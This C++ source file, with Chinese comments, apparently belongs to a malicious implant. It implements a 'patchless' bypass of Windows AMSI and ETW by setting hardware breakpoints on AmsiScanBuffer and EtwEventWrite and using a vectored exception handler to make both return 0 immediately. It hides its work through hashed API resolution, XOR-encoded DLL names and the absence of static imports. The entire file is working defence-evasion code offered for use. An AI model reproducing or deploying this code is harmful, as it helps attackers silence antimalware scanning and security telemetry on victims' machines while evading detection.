// ============================================================================
// Evasion.cpp —— patchless AMSI / ETW 抑制（硬件断点 + VEH）
//
// 一个字节都不改代码段 -> 过完整性校验，且不产生"写代码段"的内核事件。
//   DR0 = ntdll!EtwEventWrite，DR1 = amsi!AmsiScanBuffer（执行断点，命中在函数入口前）
//   VEH 收到 EXCEPTION_SINGLE_STEP 时把 RIP 改成返回地址、RSP+8、RAX=0
//   -> 相当于"函数被调用后立刻返回 0"。
//
// 调试寄存器是每线程的，而 SetThreadContext 不能作用于调用者自己：
// 起一个辅助线程，通过线程句柄改**主线程**的 CONTEXT（主线程阻塞在
// WaitForSingleObject，醒来时 DR 已生效）。
//
// 设计约束（踩过的坑）：本文件不留任何静态 Win32 导入。
// 交叉 clang(--target=mingw) 与 Debian 的 mingw g++ 链接 spec 不一致时
// __imp_GetThreadContext 之类会解析失败；agent 其余部分本来就是运行时解析，
// 这里也照做（按 djb2 哈希从 kernel32 / kernelbase 取）。
//
// ============================================================================

#include <windows.h>
#include "Evasion.h"
#include "ApiLoader.h"
#include "ProcLoader.h"
#include "utils.h"

#if defined(_WIN64) && !defined(NO_AMSI_ETW_PATCH) && !defined(LEGACY_AMSI_BYTEPATCH)

/* ---- 运行时解析的线程 API（不产生导入表条目） ---- */
typedef HANDLE (WINAPI* pfnOpenThread)(DWORD, BOOL, DWORD);
typedef BOOL   (WINAPI* pfnGetThreadContext)(HANDLE, LPCONTEXT);
typedef BOOL   (WINAPI* pfnSetThreadContext)(HANDLE, CONST CONTEXT*);
typedef DWORD  (WINAPI* pfnGetCurrentThreadId)(void);
typedef HANDLE (WINAPI* pfnCreateThread)(LPSECURITY_ATTRIBUTES, SIZE_T, LPTHREAD_START_ROUTINE, LPVOID, DWORD, LPDWORD);
typedef DWORD  (WINAPI* pfnWaitForSingleObject)(HANDLE, DWORD);
typedef BOOL   (WINAPI* pfnCloseHandle)(HANDLE);

static pfnOpenThread          pOpenThread          = NULL;
static pfnGetThreadContext    pGetThreadContext    = NULL;
static pfnSetThreadContext    pSetThreadContext    = NULL;
static pfnGetCurrentThreadId  pGetCurrentThreadId  = NULL;
static pfnCreateThread        pCreateThread        = NULL;
static pfnWaitForSingleObject pWaitForSingleObject = NULL;
static pfnCloseHandle         pCloseHandle         = NULL;

static PVOID g_EtwTarget  = NULL;
static PVOID g_AmsiTarget = NULL;
static PVOID g_VehHandle  = NULL;
static volatile LONG g_Hits = 0;

typedef PVOID (NTAPI* pfnRtlAddVectoredExceptionHandler)(ULONG, PVOID);
static pfnRtlAddVectoredExceptionHandler pRtlAddVEH = NULL;

/* 先从 kernel32 取，取不到再试 kernelbase（模块名用 HdChrA 编码，二进制里无明文） */
static PVOID ResolveApi(HMODULE hK32, HMODULE hKBase, ULONG hash)
{
	PVOID p = NULL;
	if (hK32)
		p = GetSymbolAddress(hK32, hash);
	if (!p && hKBase)
		p = GetSymbolAddress(hKBase, hash);
	return p;
}

static BOOL ResolveThreadApis(void)
{
	HMODULE hK32 = GetModuleAddress(HASH_LIB_KERNEL32);
	if (!hK32)
		return FALSE;

	HMODULE hKBase = NULL;
	{
		char name[16];
		name[0]  = HdChrA('k'); name[1]  = HdChrA('e'); name[2]  = HdChrA('r');
		name[3]  = HdChrA('n'); name[4]  = HdChrA('e'); name[5]  = HdChrA('l');
		name[6]  = HdChrA('b'); name[7]  = HdChrA('a'); name[8]  = HdChrA('s');
		name[9]  = HdChrA('e'); name[10] = HdChrA('.'); name[11] = HdChrA('d');
		name[12] = HdChrA('l'); name[13] = HdChrA('l'); name[14] = 0;
		for (int i = 0; i < 14; i++)
			name[i] = HdChrA(name[i]);
		hKBase = ApiWin->LoadLibraryA(name);
	}

	pOpenThread          = (pfnOpenThread)ResolveApi(hK32, hKBase, HASH_FUNC_OPENTHREAD);
	pGetThreadContext    = (pfnGetThreadContext)ResolveApi(hK32, hKBase, HASH_FUNC_GETTHREADCONTEXT);
	pSetThreadContext    = (pfnSetThreadContext)ResolveApi(hK32, hKBase, HASH_FUNC_SETTHREADCONTEXT);
	pGetCurrentThreadId  = (pfnGetCurrentThreadId)ResolveApi(hK32, hKBase, HASH_FUNC_GETCURRENTTHREADID);
	pCreateThread        = (pfnCreateThread)ResolveApi(hK32, hKBase, HASH_FUNC_CREATETHREAD);
	pWaitForSingleObject = (pfnWaitForSingleObject)ResolveApi(hK32, hKBase, HASH_FUNC_WAITFORSINGLEOBJECT);
	pCloseHandle         = (pfnCloseHandle)ResolveApi(hK32, hKBase, HASH_FUNC_CLOSEHANDLE);

	return pOpenThread && pGetThreadContext && pSetThreadContext && pGetCurrentThreadId &&
	       pCreateThread && pWaitForSingleObject && pCloseHandle;
}

static DWORD WINAPI ArmWorker(LPVOID param)
{
	HANDLE hTarget = (HANDLE)param;
	CONTEXT ctx;
	memset(&ctx, 0, sizeof(ctx));
	ctx.ContextFlags = CONTEXT_DEBUG_REGISTERS;

	if (!pGetThreadContext(hTarget, &ctx))
		return 1;

	if (g_EtwTarget) {
		ctx.Dr0 = (DWORD64)(ULONG_PTR)g_EtwTarget;
		ctx.Dr7 |= 0x1;                 /* L0 = 1，局部断点 0 使能 */
	}
	if (g_AmsiTarget) {
		ctx.Dr1 = (DWORD64)(ULONG_PTR)g_AmsiTarget;
		ctx.Dr7 |= 0x4;                 /* L1 = 1，局部断点 1 使能 */
	}

	pSetThreadContext(hTarget, &ctx);
	return 0;
}

static VOID ArmCurrentThread(void)
{
	HANDLE hSelf = pOpenThread(THREAD_GET_CONTEXT | THREAD_SET_CONTEXT | THREAD_SUSPEND_RESUME,
	                           FALSE, pGetCurrentThreadId());
	if (!hSelf)
		return;

	HANDLE hWorker = pCreateThread(NULL, 0, ArmWorker, hSelf, 0, NULL);
	if (hWorker) {
		pWaitForSingleObject(hWorker, 2000);
		pCloseHandle(hWorker);
	}
	pCloseHandle(hSelf);
}

static LONG NTAPI VexHandler(PEXCEPTION_POINTERS pEx)
{
	if (pEx->ExceptionRecord->ExceptionCode != (DWORD)0x80000004L)  /* STATUS_SINGLE_STEP */
		return EXCEPTION_CONTINUE_SEARCH;

	PVOID rip = (PVOID)(ULONG_PTR)pEx->ContextRecord->Rip;

	if (rip == g_EtwTarget || rip == g_AmsiTarget) {
		/* 模拟"调用后立刻返回 0"：不执行函数体 */
		pEx->ContextRecord->Rip = *(ULONG_PTR*)(ULONG_PTR)pEx->ContextRecord->Rsp;
		pEx->ContextRecord->Rsp += sizeof(ULONG_PTR);
		pEx->ContextRecord->Rax = 0;
		g_Hits++;
		return EXCEPTION_CONTINUE_EXECUTION;
	}

	return EXCEPTION_CONTINUE_SEARCH;
}

ULONG PatchlessGetHitCount(void)
{
	return (ULONG)g_Hits;
}

BOOL PatchlessAmsiEtw(void)
{
	HMODULE hNtdll = GetModuleAddress(HASH_LIB_NTDLL);
	if (!hNtdll || !ResolveThreadApis())
		return FALSE;

	/* 按哈希取（哈希宏跟随每构建种子），二进制里不留 "RtlAddVectoredExceptionHandler" 明文。
	   取不到就返回 FALSE，调用方自动回落到字节补丁路径（不会因此起不来）。 */
	pRtlAddVEH = (pfnRtlAddVectoredExceptionHandler)GetSymbolAddress(hNtdll, HASH_FUNC_RTLADDVECTOREDEXCEPTIONHANDLER);
	if (!pRtlAddVEH)
		return FALSE;

	/* 目标一：ntdll!EtwEventWrite（按 djb2 哈希取，二进制里没有明文函数名） */
	g_EtwTarget = GetSymbolAddress(hNtdll, HASH_FUNC_ETWEVENTWRITE);

	/* 目标二：amsi!AmsiScanBuffer —— amsi.dll 名字用 HdChrA 编码 */
	{
		char amsiName[10];
		amsiName[0] = HdChrA('a'); amsiName[1] = HdChrA('m'); amsiName[2] = HdChrA('s');
		amsiName[3] = HdChrA('i'); amsiName[4] = HdChrA('.'); amsiName[5] = HdChrA('d');
		amsiName[6] = HdChrA('l'); amsiName[7] = HdChrA('l'); amsiName[8] = 0;
		for (int i = 0; i < 8; i++)   /* 只解有效字符，别把结尾 0 也异或掉 */
			amsiName[i] = HdChrA(amsiName[i]);

		HMODULE hAmsi = ApiWin->LoadLibraryA(amsiName);
		if (hAmsi)
			g_AmsiTarget = GetSymbolAddress(hAmsi, HASH_FUNC_AMSISCANBUFFER);
	}

	if (!g_EtwTarget && !g_AmsiTarget)
		return FALSE;

	g_VehHandle = pRtlAddVEH(1 /*FIRST*/, (PVOID)VexHandler);
	if (!g_VehHandle)
		return FALSE;

	ArmCurrentThread();
	return TRUE;
}

#else   /* x86 / 关闭 / 旧字节补丁构建：退化为桩 */

BOOL  PatchlessAmsiEtw(void)     { return FALSE; }
ULONG PatchlessGetHitCount(void) { return 0; }

#endif
